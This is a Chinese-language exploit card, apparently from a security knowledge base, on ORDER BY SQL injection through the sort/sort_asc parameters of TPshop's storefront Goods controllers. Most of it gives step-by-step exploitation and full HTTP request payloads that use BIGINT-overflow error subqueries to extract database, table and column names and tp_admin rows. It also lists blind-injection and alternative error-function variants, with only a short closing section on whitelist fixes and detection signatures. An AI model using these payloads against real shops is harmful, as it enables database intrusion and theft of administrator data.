---
id: web-generic-sqli-tpshop-goods-sort-sort-asc-orderby-injection
title: TPshop 前台 Goods 的 sort/sort_asc 裸拼 ORDER BY：home/mobile 的 goodsList/search 排序注入，sort_asc 追加 BIGINT 溢出报错子查询逐库表列取数
type: scenario
domain: web
path: web/generic/sqli
technique: tpshop-goods-sort-orderby-injection
tags:
- sqli
- php
- thinkphp
- tpshop
- order-by
- error-based
- code-audit
- cms
- ecommerce
- injection
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1493
  verified_at: '2026-12-22T00:11:32+08:00'
  notes: 已对照原文全文与唯一本地截图（审计时间证明，无漏洞细节）核对：四处前台 sort/sort_asc order by 入口（home/mobile Goods 的 goodsList/search）、两行参数赋值、库名/库数/库名翻页/表数/表名/字段数/字段名/数据共九条 BIGINT 溢出报错 payload 与原文逐字一致，hex 常量 0x747073686f70322e302e36=tpshop2.0.6、0x74705f61646d696e=tp_admin 正确；修正 BIGINT 常量比例表述与步骤7 反引号格式；原文未给受影响版本故不设；其余 getshell/命令注入条目原文仅路径函数名、截图空缺，未成卡合理；dedup_review 已记载并复核（既有 TPshop 供应商后台卡为登录后 POST orderby1/orderby2，Niushop 卡为另一产品，本卡前台 GET 路径参数、不同 payload，独立成卡成立）；未验证点：原文截图缺失，拼接源码行与报错回显文本原文未给
url: /docs/web/generic/sqli/web-generic-sqli-tpshop-goods-sort-sort-asc-orderby-injection/
draft: false
kb_aliases:
- TPshop 前台 order by 注入
- sort_asc 排序注入
- Goods/goodsList sort 注入
- Goods/search sort 注入
- ThinkPHP order 排序参数注入
- BIGINT 溢出报错排序注入
---

## 一句话结论

TPshop（ThinkPHP5 商城）前台 `application/home/controller/Goods.php`（`goodsList()`、`search()`）与 `application/mobile/controller/Goods.php`（同两个函数）用 `$sort = I('get.sort','goods_id')`、`$sort_asc = I('get.sort_asc','asc')` 取 GET 排序参数后直接进 ORDER BY；在 `sort_asc` 值位置放 `,(SELECT 2*(IF((SELECT * FROM (SELECT CONCAT(0x2D2D2D2D,(<子查询>),0x2D2D2D2D))s), 8446744073709551610, 8446744073709551610)))` 即可借 BIGINT 溢出报错把库名、库数、表名、字段名与 `tp_admin` 等表数据逐条带出。

## 原理

- **入口与问题参数**：文章列出四处同一模式的入口——
  - `application/home/controller/Goods.php::goodsList()`，URL 形如 `http://host/Home/Goods/goodsList/id/1/sort/shop_price/sort_asc/desc`；
  - `application/home/controller/Goods.php::search()`，URL 形如 `http://host/index.php/Home/Goods/search/q/a/sort/sales_sum`；
  - `application/mobile/controller/Goods.php::goodsList()`，URL 形如 `http://host/index.php/Mobile/Goods/goodsList/id/1/sort_asc/desc`；
  - `application/mobile/controller/Goods.php::search()`，URL 形如 `http://host/index.php/Mobile/Goods/search/id/0/q/<关键词>/sort/shop_price`。
  - 四处的问题代码相同：`$sort = I('get.sort','goods_id');`（排序字段，默认 `goods_id`）、`$sort_asc = I('get.sort_asc','asc');`（排序方向，默认 `asc`）。原文只贴出这两行赋值（截图缺失，未在文字中给出后续拼接行）；从 URL 路径段 `sort/<字段>/sort_asc/<方向>` 与注入位置可知，二者被拼成 `ORDER BY $sort $sort_asc`（形如 `order($sort.' '.$sort_asc)`）进入查询，且无白名单。
- **为什么是 ORDER BY 注入**：ORDER BY 后的字段名/方向属于 SQL 语法结构，无法用占位符参数绑定，只能白名单枚举。`sort_asc` 位于方向位，其值可写成 `,(SELECT ...)`（原文 URL 中即 `sort_asc/,(SELECT ...)`，逗号前不带方向词），让 SQL 变成 `ORDER BY shop_price ,(SELECT ...)`：方向位之后可跟逗号再追加任意表达式（`ORDER BY a, expr` 合法）。
- **BIGINT 溢出报错 payload 结构**：`2*(IF((SELECT * FROM (SELECT CONCAT(0x2D2D2D2D,(SELECT ...),0x2D2D2D2D))s), 8446744073709551610, 8446744073709551610))`。
  - `<子查询>` 为要取的数据（`database()`、`COUNT(schema_name)`、`MID(schema_name,1,451)` 等），外面套 `CONCAT(0x2D2D2D2D, ..., 0x2D2D2D2D)`（前后 `----` 便于定位），再包成派生表 `(SELECT * FROM (...)s)` 当 `IF` 的条件（非空字符串为真）。
  - `IF` 两个分支都写 `8446744073709551610`（约为有符号 BIGINT 上限 9223372036854775807 的 91.6%），使 `IF` 整体折叠为一个常量；外层 `2*(...)` 得 16893488147419103220，超出有符号 BIGINT 范围，抛 `BIGINT value is out of range`。
  - 回显来源：MySQL 对该数值溢出报错会把折叠后的表达式打印进错误信息，其中原本的常量子查询已被替换成求值结果（形如 `if(('----tpshop2.0.6----'),8446744073709551610,8446744073709551610)`），于是数据随报错带出。原文截图缺失、未贴报错文本，此行为按同类 BIGINT 溢出报错注入的已知表现解释，具体回显文案与版本相关。
  - 逐条枚举：COUNT 类先取总数，再用 `MID((...),1,451)` 配合 `LIMIT k,1` 翻页取每条。文章多数 payload 外层再包 `(SELECT 8138 FROM (...)x)` 形式（8138/4362/8139/3572/1965/3302/2857 是原文各条里写死的外层常量，原文未说明其含义），首条爆库名则直接 `,(SELECT 2*(...))`。

## 触发条件

- 目标为 TPshop（ThinkPHP5）商城，前台 `Home/Goods/goodsList`、`Home/Goods/search`、`Mobile/Goods/goodsList`、`Mobile/Goods/search` 可访问（文章归为前台注入，未提登录要求）。
- `sort` / `sort_asc` 未做 `in_array` 白名单（修复应为字段与 asc/desc 枚举）。
- 数据库为 MySQL，ORDER BY 处允许标量子查询，且应用会回显数据库报错（错误调试开启）；不回显时改为布尔/时间盲注。
- 原文未标注受影响版本，卡内不设 `affected_versions`。

## 利用步骤

1. 正常访问确认参数进入排序：`/Home/Goods/goodsList/id/1/sort/shop_price/sort_asc/desc`。
2. 爆当前库名（原文首条，路径末段 `sort_asc/,(SELECT ...)`）：
   `/Home/Goods/goodsList/id/1/sort/shop_price/sort_asc/,(SELECT 2*(IF((SELECT * FROM (SELECT CONCAT(0x2D2D2D2D,(SELECT database() ),0x2D2D2D2D))s), 8446744073709551610, 8446744073709551610)))`
3. 爆库总数：`<子查询>` 换成 `SELECT IFNULL(CAST(COUNT(schema_name) AS CHAR),0x20) FROM INFORMATION_SCHEMA.SCHEMATA`，外层写 `,(SELECT 8138 FROM (SELECT 2*(IF(...))x)`。
4. 爆库名：`MID((IFNULL(CAST(schema_name AS CHAR),0x20)),1,451) FROM INFORMATION_SCHEMA.SCHEMATA LIMIT 0,1`，改 LIMIT 翻页。
5. 爆表数/表名：`INFORMATION_SCHEMA.TABLES WHERE table_schema IN (0x747073686f70322e302e36)`（hex 即 `tpshop2.0.6`），分别用 `COUNT(table_name)` 与 `MID((IFNULL(CAST(table_name AS CHAR),0x20)),1,451) ... LIMIT 2,1`。
6. 爆字段数/字段名：`INFORMATION_SCHEMA.COLUMNS WHERE table_name=0x74705f61646d696e AND table_schema=0x747073686f70322e302e36`（`tp_admin`），用 `COUNT(*)` 与 `column_name` 的 MID。
7. 取数据：``MID((IFNULL(CAST(admin_id AS CHAR),0x20)),1,451) FROM `tpshop2.0.6`.tp_admin ORDER BY admin_id LIMIT 0,1``。
8. 同 payload 换到其余三处：`Home/Goods/search/q/a/sort/sales_sum`、`Mobile/Goods/goodsList/id/1/sort_asc/desc`、`Mobile/Goods/search/id/0/q/小米/sort/shop_price`（把攻击段接在 `sort_asc/` 后或对应 `sort` 段后）。

## PoC

原文 payload（空格在浏览器中会自动编码；以下按原样给出）：

```http
GET /Home/Goods/goodsList/id/1/sort/shop_price/sort_asc/,(SELECT%202*(IF((SELECT%20*%20FROM%20(SELECT%20CONCAT(0x2D2D2D2D,(SELECT%20database()%20),0x2D2D2D2D))s),%208446744073709551610,%208446744073709551610))) HTTP/1.1
Host: target
```

```http
GET /Home/Goods/goodsList/id/1/sort/shop_price/sort_asc/,(SELECT%208138%20FROM%20(SELECT%202*(IF((SELECT%20*%20FROM%20(SELECT%20CONCAT(0x2D2D2D2D,(SELECT%20IFNULL(CAST(COUNT(schema_name)%20AS%20CHAR),0x20)%20FROM%20INFORMATION_SCHEMA.SCHEMATA),0x2D2D2D2D))s),%208446744073709551610,%208446744073709551610)))x) HTTP/1.1
Host: target
```

```http
GET /Home/Goods/goodsList/id/1/sort/shop_price/sort_asc/,(SELECT%202857%20FROM%20(SELECT%202*(IF((SELECT%20*%20FROM%20(SELECT%20CONCAT(0x2D2D2D2D,(SELECT%20MID((IFNULL(CAST(admin_id%20AS%20CHAR),0x20)),1,451)%20FROM%20`tpshop2.0.6`.tp_admin%20ORDER%20BY%20admin_id%20LIMIT%200,1),0x2D2D2D2D))s),%208446744073709551610,%208446744073709551610)))x) HTTP/1.1
Host: target
```

其余原文条目：表数 `,(SELECT 8139 FROM (SELECT 2*(IF((SELECT * FROM (SELECT CONCAT(0x2D2D2D2D,(SELECT IFNULL(CAST(COUNT(table_name) AS CHAR),0x20) FROM INFORMATION_SCHEMA.TABLES WHERE table_schema IN (0x747073686f70322e302e36)),0x2D2D2D2D))s), 8446744073709551610, 8446744073709551610)))x)`；表名 `3572 ... MID((IFNULL(CAST(table_name AS CHAR),0x20)),1,451) ... LIMIT 2,1`；字段数 `1965 ... COUNT(*) ... COLUMNS WHERE table_name=0x74705f61646d696e AND table_schema=0x747073686f70322e302e36`；字段名 `3302 ... column_name ... LIMIT 0,1`；库名 `4362 ... schema_name ... LIMIT 0,1`。

## 变体与关联

- 关联：[[web-generic-sqli-tpshop-supplier-goods-ajax-orderby-concat]]（同 TPshop，但入口是供应商后台 `Supplier/goods/ajaxGoodsList`，`orderby1/orderby2` POST、反引号包裹、需供应商登录、extractvalue/sqlmap 手法；本卡是前台 home/mobile Goods 控制器、`sort/sort_asc` 路径参数、BIGINT 溢出子查询手法）。
- 关联：[[web-generic-sqli-mysql-alternative-error-functions-version-matrix]]（`1+(IF((SELECT * FROM (...)s), ~0, ~0))` BIGINT UNSIGNED 溢出家族；本卡是同一思路的 `2*(IF(..., 8446744073709551610, 8446744073709551610))` 形式）。
- 关联：[[web-generic-sqli-niushop-goodssearchlist-order-sort-concat]]（另一商城前台 `order/sort` 的 ORDER BY 注入，POST + X-Requested-With，与本文不同产品/入口）。
- 关联：[[web-generic-sqli-tpshop-home-api-shop-field-longitude-union]]、[[web-generic-sqli-tpshop-mobile-index2-id-where-concat]]（同产品其它入口，sink 分别是 field 表达式与 where）。
- 变体：`sort` 字段位也可注入（`sort=(SELECT ...)`）；`sort_asc` 值也可写成 `desc,(SELECT ...)` 带方向；报错不回显时改 `IF(condition, SLEEP(2), 0)` 时间盲注或布尔排序差异；BIGINT 溢出被拦时换 `exp(~(...))`/`updatexml`/`extractvalue`。
- 边界：对 sort 做字段白名单、对 sort_asc 只允许 asc/desc 后失效；MySQL 版本/`sql_mode` 影响报错回显。原文同篇另列的前台 getshell（`Home/test/dlfile`、`Home/Uploadify/preview`）与后台命令注入（`Admin/Plugin/add_shipping`）在文中只有路径/函数名，截图缺失，本卡不收录。

## 检测与防御

- 修复：排序字段与方向都用白名单枚举（如 `in_array($sort, ['goods_id','shop_price','sales_sum',...])`、`in_array(strtolower($sort_asc), ['asc','desc'])`），不要将 `I('get.sort')`/`I('get.sort_asc')` 直接拼入 `order()`。
- 审计：全仓搜 `sort_asc`、`I('get.sort'`、`->order(` 与字符串拼接的排序参数；home/mobile 两套控制器同一写法需一并修。
- 检测：请求中出现 `sort_asc` 值为逗号开头或含 `,(select`、`IF(`、`CONCAT(0x2D2D2D2D`、`8446744073709551610`、`BIGINT value is out of range` 报错日志；`sort`/`sort_asc` 参数含括号、`select`、`information_schema` 等特征。
